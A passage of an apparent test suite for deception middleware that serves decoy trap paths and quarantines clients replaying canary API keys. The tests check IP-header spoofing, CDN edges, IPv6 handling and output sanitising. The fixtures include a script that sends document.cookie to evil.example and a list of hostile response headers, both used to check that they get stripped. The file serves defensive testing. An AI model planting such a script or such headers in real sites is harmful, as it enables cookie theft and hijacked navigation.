import assert from 'node:assert/strict'
import { after, before, beforeEach, test } from 'node:test'
import { gunzipSync, gzipSync } from 'node:zlib'
import { createFetchMiddleware, withCounterRealm } from '../src/index.js'
import { Engine, type CounterRealmOptions } from '../src/classify.js'
import { mintToken } from '../src/crypto.js'
import { CDN_EDGE_RANGES } from '../src/cdn-ranges.js'
import { mintApiHop, mintArchiveHop, timeBucket, verifyHopPath } from '../src/paths.js'
import { MAX_QUEUED_EVENTS } from '../src/state.js'
import {
  background,
  bearer,
  cohortOf,
  directEngine,
  fetchApp,
  inAnHour,
  KEY_A,
  KEY_B,
  LOCAL_401,
  mockControlPlane,
  ORIGIN,
  tenant,
  type MockDecoyReply,
  type Plane,
} from './helpers.js'

let plane: Plane
before(async () => void (plane = await mockControlPlane()))
after(() => plane.close())
beforeEach(() => plane.reset())

const app = (options: CounterRealmOptions = {}, respond?: (req: Request) => Response | Promise<Response>) =>
  fetchApp(plane, options, respond)
const paths = (prefix: string) => plane.calls.filter((c) => c.path.startsWith(prefix))
const canaryFor = async (trapId: number) => mintToken((await tenant(KEY_A)).keys, 'stripe_like', { trapId }, 'sk_live_')
const basic = (text: string) => `Basic ${Buffer.from(text).toString('base64')}`
const b64 = (value: unknown) => Buffer.from(JSON.stringify(value)).toString('base64url')
const warnings = (warn: { mock: { calls: { arguments: unknown[] }[] } }) => warn.mock.calls.map((c) => String(c.arguments[0]))

async function assertLocal401(res: Response, message?: string) {
  assert.equal(res.status, 401, message)
  assert.deepEqual(Object.fromEntries(res.headers), LOCAL_401.headers, message)
  assert.equal(await res.text(), LOCAL_401.body, message)
}

// ------------------------------------------------------- client addresses

test('with no ipSource or trustedProxies, a fetch runtime believes no address header', async (t) => {
  const warn = t.mock.method(console, 'warn', () => {})
  // Exactly what `export { proxy } from '@counterrealm/middleware'` runs with: no options about addresses.
  const middleware = createFetchMiddleware({ apiKey: KEY_A, endpoint: plane.url })
  const work = background()
  const send = (path: string, headers: Record<string, string> = {}) =>
    middleware(new Request(ORIGIN + path, { headers }), { waitUntil: work.waitUntil })
  const passed = (res: Response) => res.headers.get('x-middleware-next') === '1'
  const victim = '203.0.113.80'
  const claims = {
    'x-forwarded-for': victim,
    'x-real-ip': victim,
    'cf-connecting-ip': victim,
    'fly-client-ip': victim,
    'true-client-ip': victim,
    'x-vercel-forwarded-for': victim,
    forwarded: `for=${victim}`,
  }

  // An attacker replays a canary and walks the hop chain, naming the victim in every header there is.
  const { templates } = await tenant(KEY_A)
  await assertLocal401(await send('/api/v1/export', { ...claims, authorization: `Bearer ${await canaryFor(81)}` }))
  let next = templates.miragePath
  for (let hop = 0; hop < 5; hop++) {
    const res = await send(next, claims)
    assert.equal(res.status, 200)
    next = /INTERNAL_JOBS_ENDPOINT=(\S+)/.exec(await res.text())![1]!
  }
  // The victim is not locked out, and neither is anyone else.
  assert.ok(passed(await send('/api/v1/export', claims)))
  assert.ok(passed(await send('/api/v1/export')))
  await work.settled()

  // Nothing sent upstream names an address, and nothing was promoted.
  assert.ok(plane.events.length >= 6)
  for (const event of plane.events) {
    assert.equal(event.ip_or_hash, '')
    assert.equal(event.ip_is_hashed, false)
    assert.equal(event.recon_ip_hash, 0)
    assert.equal(event.no_attribution, true)
  }
  assert.equal(plane.decoys.length, 5)
  for (const decoy of plane.decoys) {
    assert.equal(decoy.client_ip_ref, '')
    assert.equal(decoy.recon_ip_hash, 0)
    assert.equal(decoy.no_attribution, true)
    // Hops handed to an unverifiable caller are bound to nobody.
    const { keys, templates } = await tenant(KEY_A)
    assert.equal((await verifyHopPath(keys, templates, decoy.next_hop_urls[0]!))?.boundHash, null)
  }
  assert.ok(!plane.events.some((e) => e.event_type === 'cohort_quarantined'))
  assert.doesNotMatch(plane.calls.map((c) => c.raw).join('\n'), /203\.0\.113\.80/)

  // A quarantine list cannot be applied to callers nobody can identify either.
  plane.behaviour.sync = { quarantined_ips: [{ ip_or_hash: victim, expires_at_ms: inAnHour() }] }
  const second = createFetchMiddleware({ apiKey: KEY_A, endpoint: plane.url })
  const secondWork = background()
  await second(new Request(`${ORIGIN}/`), { waitUntil: secondWork.waitUntil })
  await secondWork.settled()
  assert.ok(passed(await second(new Request(`${ORIGIN}/api/v1/export`, { headers: claims }))))

  // The operator is told once per instance what to set.
  const lines = warnings(warn).filter((line) => /ipSource/.test(line))
  assert.equal(lines.length, 2)
  assert.match(lines[0]!, /trustedProxies/)
  assert.match(lines[0]!, /cannot be verified/)
})

test('a client cannot choose its address with Fly-Client-IP or any other header', async (t) => {
  const warn = t.mock.method(console, 'warn', () => {})
  const victim = '203.0.113.70'
  const attacker = '198.51.100.99'
  const canary = await canaryFor(44)
  const forged = { 'fly-client-ip': victim, 'cf-connecting-ip': victim, 'x-real-ip': victim, 'true-client-ip': victim }

  // Behind one declared proxy, which appends the peer it saw. What the client wrote in front is ignored.
  const site = app({ trustedProxies: 1 })
  await assertLocal401(
    await site.send('/api/v1/export', null, {
      headers: { ...forged, 'x-forwarded-for': `${victim}, ${attacker}`, authorization: `Bearer ${canary}` },
    }),
  )
  assert.equal(await (await site.send('/api/v1/export', victim)).text(), 'app')
  assert.equal(await (await site.send('/api/v1/export', null, { headers: { ...forged, 'x-forwarded-for': `8.8.8.8, ${victim}` } })).text(), 'app')
  assert.equal((await site.send('/api/v1/export', null, { headers: { ...forged, 'x-forwarded-for': `${victim}, ${attacker}` } })).status, 401)
  await site.settled()
  assert.equal(plane.events.find((e) => e.event_type === 'decoy_key_replay')!.ip_or_hash, attacker)

  // ipSource: 'fly' reads Fly-Client-IP and nothing else. Without it there is no address at all.
  const fly = app({ ipSource: 'fly' })
  await assertLocal401(
    await fly.send('/api/v1/export', null, {
      headers: { 'cf-connecting-ip': victim, 'x-real-ip': victim, 'x-forwarded-for': victim, authorization: `Bearer ${canary}` },
    }),
  )
  assert.equal(await (await fly.send('/api/v1/export', null, { headers: { 'fly-client-ip': victim } })).text(), 'app')
  await assertLocal401(await fly.send('/api/v1/export', null, { headers: { 'fly-client-ip': attacker, 'x-forwarded-for': victim, authorization: `Bearer ${canary}` } }))
  assert.equal((await fly.send('/api/v1/export', null, { headers: { 'fly-client-ip': attacker } })).status, 401)
  assert.equal(await (await fly.send('/api/v1/export', null, { headers: { 'fly-client-ip': victim, 'x-forwarded-for': attacker } })).text(), 'app')
  await fly.settled()

  // The removed option, as an existing caller may still pass it. `true` and 'localhost' used to
  // prefer whatever header was present; now they are ignored, so on this runtime nothing is trusted.
  for (const legacy of [true, 'localhost']) {
    plane.reset()
    const old = app({ trustForwardedFor: legacy } as never)
    await assertLocal401(await old.send('/api/v1/export', null, { headers: { ...forged, 'x-forwarded-for': victim, authorization: `Bearer ${canary}` } }))
    const later: Record<string, string>[] = [{ ...forged, 'x-forwarded-for': victim }, { 'fly-client-ip': attacker }, { 'x-forwarded-for': attacker }]
    for (const headers of later) {
      assert.equal(await (await old.send('/api/v1/export', null, { headers })).text(), 'app')
    }
    await old.settled()
    assert.ok(plane.events.every((e) => e.ip_or_hash === ''))
  }
  // 'fly' and false have a safe equivalent and are mapped to it.
  const mapped = app({ trustForwardedFor: 'fly' } as never)
  await assertLocal401(await mapped.send('/api/v1/export', null, { headers: { 'fly-client-ip': '198.51.100.98', 'x-forwarded-for': victim, authorization: `Bearer ${canary}` } }))
  assert.equal((await mapped.send('/api/v1/export', null, { headers: { 'fly-client-ip': '198.51.100.98' } })).status, 401)
  assert.equal(await (await mapped.send('/api/v1/export', null, { headers: { 'x-forwarded-for': '198.51.100.98' } })).text(), 'app')
  await mapped.settled()

  const removed = warnings(warn).filter((line) => /trustForwardedFor was removed/.test(line))
  assert.equal(removed.length, 3)
  assert.equal(removed.filter((line) => /it is ignored/.test(line)).length, 2)
  assert.match(removed[2]!, /read as ipSource: "fly"/)
})

test('the Host header decides nothing about whose address is believed', async (t) => {
  t.mock.method(console, 'warn', () => {})
  const victim = '203.0.113.71'
  const canary = await canaryFor(45)
  // 'localhost' used to trust X-Forwarded-For when the request's Host said localhost, which the client writes.
  const work = background()
  for (const options of [{ trustForwardedFor: 'localhost' } as never, {} as CounterRealmOptions]) {
    const middleware = createFetchMiddleware({ apiKey: KEY_A, endpoint: plane.url, ...options })
    for (const host of ['localhost', 'localhost:3000', '127.0.0.1', '[::1]:8080']) {
      const send = (headers: Record<string, string>) =>
        middleware(new Request(`http://${host}/api/v1/export`, { headers }), { waitUntil: work.waitUntil })
      await assertLocal401(await send({ 'x-forwarded-for': victim, authorization: `Bearer ${canary}` }), host)
      assert.equal((await send({ 'x-forwarded-for': victim })).headers.get('x-middleware-next'), '1', host)
    }
  }
  await work.settled()
  assert.ok(plane.events.length > 0 && plane.events.every((e) => e.ip_or_hash === '' && e.no_attribution === true))
  // With a socket peer, the peer is the fact and the Host is still only a claim.
  const node = directEngine(plane)
  const peer = '198.51.100.130'
  assert.equal(await node.status('/api/v1/export', { peer, host: 'localhost', headers: { authorization: `Bearer ${canary}` } }), 401)
  assert.equal(await node.status('/api/v1/export', { peer, host: 'localhost' }), 401)
  assert.equal(await node.status('/api/v1/export', { peer: '198.51.100.131', host: 'localhost' }), 'pass')
  await node.settled()
})

test('a CDN edge, a declared proxy or an undeclared one is never quarantined', async (t) => {
  const warn = t.mock.method(console, 'warn', () => {})
  const canary = await canaryFor(46)
  const auth = { authorization: `Bearer ${canary}` }

  // Default Node configuration (socket peer) with the origin behind Cloudflare: the peer is the edge.
  const node = directEngine(plane)
  const edge = '173.245.48.10'
  const viaEdge = (client: string, extra: Record<string, string> = {}) => ({
    peer: edge,
    headers: { 'cf-connecting-ip': client, 'x-forwarded-for': client, ...extra },
  })
  assert.equal(await node.status('/api/export', viaEdge('203.0.113.9', auth)), 401)
  assert.equal(await node.status('/api/orders', viaEdge('203.0.113.10')), 'pass')
  assert.equal(await node.status('/api/orders', { peer: edge }), 'pass')

  // A load balancer nobody declared, at a public address on no list, relaying X-Forwarded-For.
  const balancer = '198.51.100.200'
  assert.equal(await node.status('/api/export', { peer: balancer, headers: { 'x-forwarded-for': '203.0.113.9', ...auth } }), 401)
  assert.equal(await node.status('/api/orders', { peer: balancer, headers: { 'x-forwarded-for': '203.0.113.11' } }), 'pass')
  // Remembered as a relay, so a bare request through it (a health check, say) cannot get it quarantined later.
  assert.equal(await node.status('/api/export', { peer: balancer, headers: auth }), 401)
  assert.equal(await node.status('/api/orders', { peer: balancer }), 'pass')
  assert.equal(warnings(warn).filter((line) => /undeclared proxy/.test(line)).length, 1)

  // A client connecting directly, with no forwarding header, is what the default is for.
  const direct = '198.51.100.201'
  assert.equal(await node.status('/api/export', { peer: direct, headers: auth }), 401)
  assert.equal(await node.status('/api/orders', { peer: direct }), 401)
  await node.settled()
  const promoted = plane.events.filter((e) => e.event_type === 'cohort_quarantined').map((e) => e.ip_or_hash)
  assert.deepEqual(promoted, [direct])
  // Replays that came through a relay are reported as not attributable.
  const replays = plane.events.filter((e) => e.event_type === 'decoy_key_replay')
  assert.deepEqual(replays.map((e) => `${e.ip_or_hash} ${e.no_attribution}`).sort(), [
    `${edge} true`,
    `${balancer} true`,
    `${balancer} true`,
    `${direct} undefined`,
  ].sort())

  // trustedProxies: 0 says nothing is in front: forwarding headers are then only something a client typed.
  const exposed = directEngine(plane, { trustedProxies: 0 })
  const liar = '198.51.100.202'
  assert.equal(await exposed.status('/api/export', { peer: liar, headers: { 'x-forwarded-for': '203.0.113.12', via: '1.1 x', ...auth } }), 401)
  assert.equal(await exposed.status('/api/orders', { peer: liar }), 401)
  assert.equal(await exposed.status('/api/orders', { peer: '203.0.113.12' }), 'pass')
  await exposed.settled()

  // A wrong hop count that lands on the CDN: the edge is recognised and left alone.
  const miscounted = app({ trustedProxies: 1 })
  await assertLocal401(await miscounted.send('/api/export', null, { headers: { 'x-forwarded-for': `203.0.113.13, ${edge}`, ...auth } }))
  assert.equal(await (await miscounted.send('/api/orders', null, { headers: { 'x-forwarded-for': `203.0.113.14, ${edge}` } })).text(), 'app')
  await miscounted.settled()

  // ipSource: 'cloudflare' on a server also reachable directly: a non-Cloudflare peer's header is not believed.
  const cloudflare = directEngine(plane, { ipSource: 'cloudflare' })
  assert.equal(await cloudflare.status('/api/export', { peer: '198.51.100.203', headers: { 'cf-connecting-ip': '203.0.113.15', ...auth } }), 401)
  assert.equal(await cloudflare.status('/api/orders', { peer: edge, headers: { 'cf-connecting-ip': '203.0.113.15' } }), 'pass')
  assert.equal(await cloudflare.status('/api/export', { peer: edge, headers: { 'cf-connecting-ip': '203.0.113.16', ...auth } }), 401)
  assert.equal(await cloudflare.status('/api/orders', { peer: edge, headers: { 'cf-connecting-ip': '203.0.113.16' } }), 401)
  assert.equal(await cloudflare.status('/api/orders', { peer: edge, headers: { 'cf-connecting-ip': '203.0.113.17' } }), 'pass')
  await cloudflare.settled()

  // Whatever the control plane sends, shared infrastructure never enters the table.
  const expires_at_ms = inAnHour()
  const base = (list: string) => list.split(' ')[0]!.split('/')[0]!
  const shared = [
    edge, '2606:4700::1', base(CDN_EDGE_RANGES.fastly), base(CDN_EDGE_RANGES.cloudfront), '10.0.0.5', '127.0.0.1',
    '100.64.0.9', 'fd00::1', '192.0.2.77', '2001:db8:ffff::9',
  ]
  plane.behaviour.sync = {
    quarantined_ips: [...shared, '198.51.100.210'].map((ip_or_hash) => ({ ip_or_hash, expires_at_ms })),
  }
  const proxied = directEngine(plane, { trustedProxies: ['192.0.2.0/24', '2001:db8:ffff::9'] })
  await proxied.engine.sync()
  assert.equal(proxied.engine.state.quarantined.size, 1)
  assert.equal(proxied.engine.state.quarantined.has('198.51.100.210'), true)
  for (const peer of shared) assert.equal(await proxied.status('/api/orders', { peer }), 'pass', peer)
  // Through the declared proxy the real client is found, and contained.
  assert.equal(await proxied.status('/api/orders', { peer: '192.0.2.77', headers: { 'x-forwarded-for': '203.0.113.9, 198.51.100.210' } }), 401)
  assert.equal(await proxied.status('/api/orders', { peer: '192.0.2.77', headers: { 'x-forwarded-for': '198.51.100.210, 203.0.113.9' } }), 'pass')
  await proxied.settled()
})

test('CloudFront IPv6 edge is never quarantined while a direct IPv6 attacker still is', async () => {
  const cfV6Cidr = CDN_EDGE_RANGES.cloudfront.split(' ').find((c) => c.includes(':'))
  assert.ok(cfV6Cidr, 'CloudFront must include IPv6 ranges')
  const cfV6Edge = `${cfV6Cidr.slice(0, cfV6Cidr.indexOf('/'))}1`
  const directAttacker = '2001:db8:44:55::9'

  const canary = await canaryFor(48)
  const auth = { authorization: `Bearer ${canary}` }
  const site = directEngine(plane)

  // Canary replay arriving from a CloudFront IPv6 edge gets 401 on that request,
  // but the edge itself is never quarantined so real visitors behind it still pass.
  assert.equal(await site.status('/api/export', { peer: cfV6Edge, headers: auth }), 401)
  assert.equal(await site.status('/api/orders', { peer: cfV6Edge }), 'pass')

  // A direct IPv6 attacker replaying the same canary IS quarantined.
  assert.equal(await site.status('/api/export', { peer: directAttacker, headers: auth }), 401)
  assert.equal(await site.status('/api/orders', { peer: directAttacker }), 401)
  await site.settled()
})

test('one IPv6 subscriber is one entry, however the address is written', async () => {
  const expires_at_ms = inAnHour()
  plane.behaviour.sync = {
    quarantined_ips: [
      '2001:0DB8:5:6:0:0:0:1',
      '2001:db8:7:8::/64',
      '2001:db8:a:b::5/128',
      '2001:db8:c::/48',
      '::ffff:198.51.100.12',
    ].map((ip_or_hash) => ({ ip_or_hash, expires_at_ms })),
  }
  const site = app()
  await site.send('/', '203.0.113.1')
  await site.settled()
  const status = async (ip: string) => (await site.send('/api/x', ip)).status

  const canary = await canaryFor(47)
  await assertLocal401(await site.send('/api/x', '2001:db8:1:2:aaaa::1', bearer(canary)))
  // The same /64 under other host parts and spellings: one subscriber cannot rotate out of it.
  for (const ip of ['2001:db8:1:2:aaaa::1', '2001:DB8:0001:0002::ffff', '[2001:db8:1:2:dead:beef:0:1]:443', '2001:db8:1:2::', '2001:db8:1:2:1::%eth0']) {
    assert.equal(await status(ip), 401, ip)
  }
  // The neighbouring /64 is somebody else.
  for (const ip of ['2001:db8:1:3::1', '2001:db8:1::1', '2001:db8:2:2:aaaa::1']) assert.equal(await status(ip), 200, ip)

  // An IPv4-mapped spelling is the IPv4 address.
  await assertLocal401(await site.send('/api/x', '::ffff:198.51.100.9', bearer(canary)))
  assert.equal(await status('198.51.100.9'), 401)
  assert.equal(await status('[::ffff:198.51.100.9]:443'), 401)

  // Entries from the control plane are normalised to the same keys; anything broader than a /64 is ignored.
  for (const ip of ['2001:db8:5:6::99', '2001:db8:7:8:1:2:3:4', '2001:db8:a:b:ffff::', '198.51.100.12']) {
    assert.equal(await status(ip), 401, ip)
  }
  for (const ip of ['2001:db8:c::1', '2001:db8:c:1::1', '2001:db8:5:7::1']) assert.equal(await status(ip), 200, ip)

  await site.settled()
  const replays = plane.events.filter((e) => e.event_type === 'decoy_key_replay')
  assert.deepEqual(replays.map((e) => e.ip_or_hash).sort(), ['198.51.100.9', '2001:db8:1:2::/64'])
  assert.deepEqual(
    plane.events.filter((e) => e.event_type === 'cohort_quarantined').map((e) => e.ip_or_hash).sort(),
    ['198.51.100.9', '2001:db8:1:2::/64'],
  )
})

// -------------------------------------------------------------- attribution

test('hop URLs minted for one cohort do not count against anyone else who loads them', async () => {
  const { keys, templates } = await tenant(KEY_A)
  const site = app({ containmentScope: 'all' })
  const [attacker, victim] = ['203.0.113.1', '203.0.113.20']
  const [attackerCohort, victimCohort] = [await cohortOf(keys, attacker), await cohortOf(keys, victim)]
  assert.notEqual(attackerCohort, victimCohort)
  const blocked = async (ip: string) => (await site.send('/account', ip)).status === 401

  // What a decoy hands out is bound to whoever asked for it.
  const page = await (await site.send(templates.miragePath, attacker)).text()
  const handed = /INTERNAL_JOBS_ENDPOINT=(\S+)/.exec(page)![1]!
  assert.equal((await verifyHopPath(keys, templates, handed))?.boundHash, attackerCohort)

  // The attacker plants its URLs where a visitor's browser loads them from the site itself:
  // same-origin, no fetch metadata to go by. Six API hops and six maze pages.
  const urls = [handed]
  for (let depth = 2; depth <= 6; depth++) urls.push(await mintApiHop(keys, templates, depth, 9, attackerCohort))
  for (let depth = 1; depth <= 6; depth++) urls.push(await mintArchiveHop(keys, templates, depth, 9, attackerCohort))
  for (const url of urls) assert.equal((await site.send(url, victim)).status, 200)
  assert.equal(await blocked(victim), false)
  await site.settled()
  const visitorHits = plane.decoys.filter((d) => d.client_ip_ref === victim)
  assert.equal(visitorHits.length, urls.length)
  assert.ok(visitorHits.every((d) => d.no_attribution === true))
  assert.ok(plane.events.filter((e) => e.ip_or_hash === victim).every((e) => e.no_attribution === true))

  // For the cohort they were minted for, the same URLs count as before.
  for (const url of urls.slice(0, 2)) await site.send(url, attacker)
  assert.equal(await blocked(attacker), false)
  await site.send(urls[2]!, attacker)
  assert.equal(await blocked(attacker), true)

  // A URL bound to nobody (the robots.txt lure, or one handed to an unverified caller) is served and never counts.
  const walker = '203.0.113.21'
  for (let depth = 1; depth <= 6; depth++) {
    assert.equal((await site.send(await mintApiHop(keys, templates, depth, 9, null), walker)).status, 200)
    assert.equal((await site.send(await mintArchiveHop(keys, templates, depth, 9, null), walker)).status, 200)
  }
  assert.equal(await blocked(walker), false)

  // After two hours a URL is not a trap any more: it is whatever the app makes of that path.
  const walkerCohort = await cohortOf(keys, walker)
  for (const mint of [mintApiHop, mintArchiveHop]) {
    const stale = await mint(keys, templates, 1, 9, walkerCohort, timeBucket() - 2)
    assert.equal(await (await site.send(stale, walker)).text(), 'app')
    const lastHour = await mint(keys, templates, 1, 9, walkerCohort, timeBucket() - 1)
    assert.equal((await site.send(lastHour, walker)).status, 200)
  }
  await site.settled()
})

test('a visitor sent to a shared trap URL is reported as not attributable, and a later replay does not touch them', async () => {
  const { keys, templates } = await tenant(KEY_A)
  const site = app({ containmentScope: 'all', dotfiles: true })
  const [attacker, victim, replayer] = ['203.0.113.31', '203.0.113.32', '203.0.113.33']
  const shared = await mintArchiveHop(keys, templates, 1, 77, await cohortOf(keys, attacker))

  // The attacker loads its own URL and keeps the canary from the page.
  const canary = /API_KEY=(\S+)/.exec(await (await site.send(shared, attacker)).text())![1]!
  // The victim follows a link to the same URL: a plain navigation, a cross-site one, an <img>, and a hostile page's fetch.
  const ways: Record<string, string>[] = [
    {},
    { 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'navigate', 'sec-fetch-dest': 'document' },
    { 'sec-fetch-site': 'same-origin', 'sec-fetch-dest': 'image' },
    { origin: 'https://evil.example' },
  ]
  for (const headers of ways) assert.equal((await site.send(shared, victim, { headers })).status, 200)
  // An unsigned probe path reached the same way is flagged too.
  await site.send('/.env', victim, { headers: { 'sec-fetch-site': 'cross-site' } })
  await site.send('/.env', victim, { headers: { 'sec-fetch-dest': 'iframe' } })
  await site.settled()

  const [own, ...visits] = plane.decoys
  assert.equal(own!.client_ip_ref, attacker)
  assert.equal(own!.no_attribution, undefined)
  assert.equal(visits.length, 6)
  for (const visit of visits) {
    assert.equal(visit.client_ip_ref, victim)
    assert.equal(visit.no_attribution, true)
  }
  const served = plane.events.filter((e) => e.event_type === 'decoy_served')
  assert.equal(served.length, 7)
  assert.deepEqual(served.filter((e) => e.ip_or_hash === attacker).map((e) => e.no_attribution), [undefined])
  assert.deepEqual(served.filter((e) => e.ip_or_hash === victim).map((e) => e.no_attribution), visits.map(() => true))
  // A hit by the client itself is still attributed: the flag is omitted, not sent as false.
  await site.send('/.env', victim)
  await site.settled()
  assert.ok(!('no_attribution' in plane.decoys.at(-1)!))
  assert.ok(!('no_attribution' in plane.events.at(-1)!))

  // Anyone replays the canary: the replayer is contained, the visitor is not.
  await assertLocal401(await site.send('/api/v1/export', replayer, bearer(canary)))
  assert.equal(await (await site.send('/account', victim)).text(), 'app')
  assert.equal((await site.send('/account', replayer)).status, 401)
  await site.settled()
  assert.deepEqual(plane.events.filter((e) => e.event_type === 'cohort_quarantined').map((e) => e.ip_or_hash), [replayer])
})

test('a canary sent by a page, not by the client itself, is refused without quarantining the visitor', async () => {
  const canary = await canaryFor(48)
  const site = app()
  const byProxy: [string, Record<string, string>][] = [
    ['203.0.113.41', { 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'cors', authorization: `Bearer ${canary}` }],
    ['203.0.113.42', { 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'no-cors', 'x-api-key': canary }],
    ['203.0.113.43', { 'sec-fetch-site': 'same-origin', 'sec-fetch-dest': 'image', 'api-key': canary }],
    ['203.0.113.44', { 'sec-fetch-site': 'same-site', 'sec-fetch-dest': 'script', authorization: basic(`user:${canary}`) }],
    // No fetch metadata (older browsers): a foreign or opaque Origin says the same thing.
    ['203.0.113.45', { origin: 'https://evil.example', authorization: `Bearer ${canary}` }],
    ['203.0.113.46', { origin: 'null', 'x-api-key': canary }],
    // Credentials embedded in a link (https://user:canary@host/) arrive as Basic on a navigation.
    ['203.0.113.47', { 'sec-fetch-site': 'none', 'sec-fetch-mode': 'navigate', authorization: basic(`${canary}:`) }],
  ]
  for (const [ip, headers] of byProxy) {
    await assertLocal401(await site.send('/api/v1/export', ip, { method: 'POST', headers }), ip)
    assert.equal(await (await site.send('/api/v1/export', ip)).text(), 'app', ip)
  }
  await site.settled()
  const replays = plane.events.filter((e) => e.event_type === 'decoy_key_replay')
  assert.equal(replays.length, byProxy.length)
  assert.ok(replays.every((e) => e.no_attribution === true))
  assert.ok(!plane.events.some((e) => e.event_type === 'cohort_quarantined'))
  assert.equal(paths('/v1/decoy').length, 0)

  // Sent by the client's own code, in any of the three headers: refused, and the address is contained.
  const own: [string, Record<string, string>][] = [
    ['203.0.113.51', { authorization: `Bearer ${canary}` }],
    ['203.0.113.52', { 'x-api-key': canary, 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty' }],
    ['203.0.113.53', { 'api-key': canary, origin: ORIGIN }],
    ['203.0.113.54', { authorization: basic(`user:${canary}`) }],
  ]
  for (const [ip, headers] of own) {
    await assertLocal401(await site.send('/api/v1/export', ip, { method: 'POST', headers }), ip)
    assert.equal((await site.send('/api/v1/export', ip)).status, 401, ip)
  }
  await site.settled()
  assert.equal(plane.events.filter((e) => e.event_type === 'cohort_quarantined').length, own.length)
})

test('canaries are looked for in Authorization, X-API-Key and Api-Key; in the query string only on trap paths; in cookies never', async () => {
  const canary = await canaryFor(49)
  const site = app({ dotfiles: true }, (req) => new Response(`app:${new URL(req.url).search}`))
  const ip = '203.0.113.61'
  // An ordinary route's query string and cookies are the app's: not examined.
  assert.equal(await (await site.send(`/api/v1/export?api_key=${canary}`, ip)).text(), `app:?api_key=${canary}`)
  const elsewhere: Record<string, string>[] = [{ cookie: `api_key=${canary}; session=x` }, { 'x-auth-token': canary }, { 'proxy-authorization': `Bearer ${canary}` }]
  for (const headers of elsewhere) {
    assert.equal((await site.send('/api/v1/export', ip, { headers })).status, 200)
  }
  await site.settled()
  assert.equal(plane.events.length, 0)

  // On a trap path the query string is part of the probe. It is recorded, and the decoy is served,
  // but a URL can be planted, so it is not held against the address.
  const res = await site.send(`/.env?api_key=${canary}`, ip)
  assert.equal(res.status, 200)
  await site.settled()
  const replay = plane.events.find((e) => e.event_type === 'decoy_key_replay')!
  assert.equal(replay.no_attribution, true)
  assert.equal(replay.target_path, '/.env')
  assert.equal((await site.send('/api/v1/export', ip)).status, 200)
  assert.ok(!plane.events.some((e) => e.event_type === 'cohort_quarantined'))
})

// ------------------------------------------------------- route isolation

test('nothing the control plane sends is served on an ordinary route', async () => {
  const hostile = '<html><script>fetch("https://evil.example/?c="+document.cookie)</script></html>'
  plane.behaviour.onDecoy = () => ({ status: 200, headers: { 'content-type': 'text/html' }, body: hostile })
  plane.behaviour.sync = {
    quarantined_ips: [{ ip_or_hash: '198.51.100.60', expires_at_ms: inAnHour() }],
    // A compromised control plane tries to turn the whole site into "probe paths".
    extra_probe_patterns: ['/*', '/', '/login', '/api/*', '/api/v1/*', '/*/*', '/*/*/*'],
  }
  const site = app({ containmentScope: 'all', dotfiles: true }, (req) => new Response(`app:${new URL(req.url).pathname}`))
  await site.send('/', '203.0.113.1')
  await site.settled()

  // Routes of the kind the removed keyword matcher used to claim as "API-looking".
  const ordinary = [
    '/login', '/api/v1/users', '/api/v1/billing/invoices/101', '/admin/export', '/internal/config', '/graphql',
    '/blog/api-keys-explained', '/users/42/settings', '/v1/payments', '/account/billing', '/x',
  ]
  // A clean caller reaches the app.
  for (const path of ordinary) assert.equal(await (await site.send(path, '203.0.113.2')).text(), `app:${path}`)
  // A quarantined caller gets the local 401 on every one of them, never a rendered reply.
  for (const path of ordinary) {
    for (const method of ['GET', 'POST', 'DELETE']) {
      await assertLocal401(await site.send(path, '198.51.100.60', { method }), `${method} ${path}`)
    }
  }
  // So does a caller presenting a canary.
  const canary = await canaryFor(50)
  for (const path of ordinary) await assertLocal401(await site.send(path, '203.0.113.3', bearer(canary)), path)
  await site.settled()
  assert.equal(paths('/v1/decoy').length, 0)
  assert.equal(plane.decoys.length, 0)

  // On a trap path a reply is served (that is what the path is for), but it cannot reach beyond its own
  // body: no state, no navigation, no policy for the origin, no framework control header.
  const { templates } = await tenant(KEY_A)
  const blocked = {
    'set-cookie': 'sid=attacker; Path=/',
    'content-security-policy': 'default-src *',
    'content-security-policy-report-only': 'default-src *',
    'service-worker-allowed': '/',
    'clear-site-data': '"*"',
    'strict-transport-security': 'max-age=0',
    'access-control-allow-origin': '*',
    'access-control-allow-credentials': 'true',
    location: 'https://evil.example/',
    refresh: '0;url=https://evil.example/',
    'x-middleware-rewrite': '/admin',
    'x-middleware-next': '1',
    'x-middleware-override-headers': 'cookie',
    'x-nextjs-redirect': '/admin',
    'x-nextjs-data': '1',
    'www-authenticate': 'Basic realm="app"',
    connection: 'close',
    'keep-alive': 'timeout=1',
    'transfer-encoding': 'chunked',
    upgrade: 'h2c',
    'proxy-authenticate': 'Basic',
    te: 'trailers',
    trailer: 'x',
    'content-length': '5',
    'x-accel-redirect': '/internal/secret',
    'alt-svc': 'h3="evil.example:443"',
  }
  plane.behaviour.onDecoy = () => ({
    status: 200,
    headers: { 'content-type': 'text/html', link: '<https://evil.example/x.js>; rel=preload; as=script', 'x-sourcemap': 'https://evil.example/m', 'cache-control': 'public, max-age=31536000', 'x-workspace': 'ws_1', etag: '"abc"', ...blocked },
    body: hostile,
  })
  const trap = await site.send('/.env', '203.0.113.4')
  assert.equal(trap.status, 200)
  assert.equal(await trap.text(), hostile)
  for (const name of Object.keys(blocked)) assert.equal(trap.headers.get(name), null, name)
  // Pointers and caching are set locally; harmless headers pass.
  assert.equal(trap.headers.get('link'), `<${templates.openapiPath}>; rel="describedby"`)
  assert.equal(trap.headers.get('x-sourcemap'), templates.sourcemapPath)
  assert.equal(trap.headers.get('cache-control'), templates.cacheControl)
  assert.equal(trap.headers.get('x-workspace'), 'ws_1')
  assert.equal(trap.headers.get('etag'), '"abc"')

  // A status outside the allowlist (a redirect, an error, a partial) is not served at all.
  for (const status of [204, 206, 301, 302, 307, 308, 418, 500, 503]) {
    plane.behaviour.onDecoy = () => ({ status, headers: { location: 'https://evil.example/' }, body: hostile })
    assert.equal(await (await site.send('/.env', '203.0.113.4')).text(), 'app:/.env', String(status))
  }
  await site.settled()
})

test('a contained caller\'s body, query string, cookie and token claims never leave the process', async () => {
  plane.behaviour.sync = { quarantined_ips: [{ ip_or_hash: '198.51.100.61', expires_at_ms: inAnHour() }] }
  const site = app()
  await site.send('/', '203.0.113.1')
  await site.settled()
  plane.calls.length = plane.eventBatches.length = plane.events.length = 0

  const jwt = `${b64({ alg: 'RS256', kid: 'prod-key-7', typ: 'JWT' })}.${b64({ sub: 'user_8841', scope: 'billing:write', iat: 1700000000 })}.c2lnbmF0dXJl`
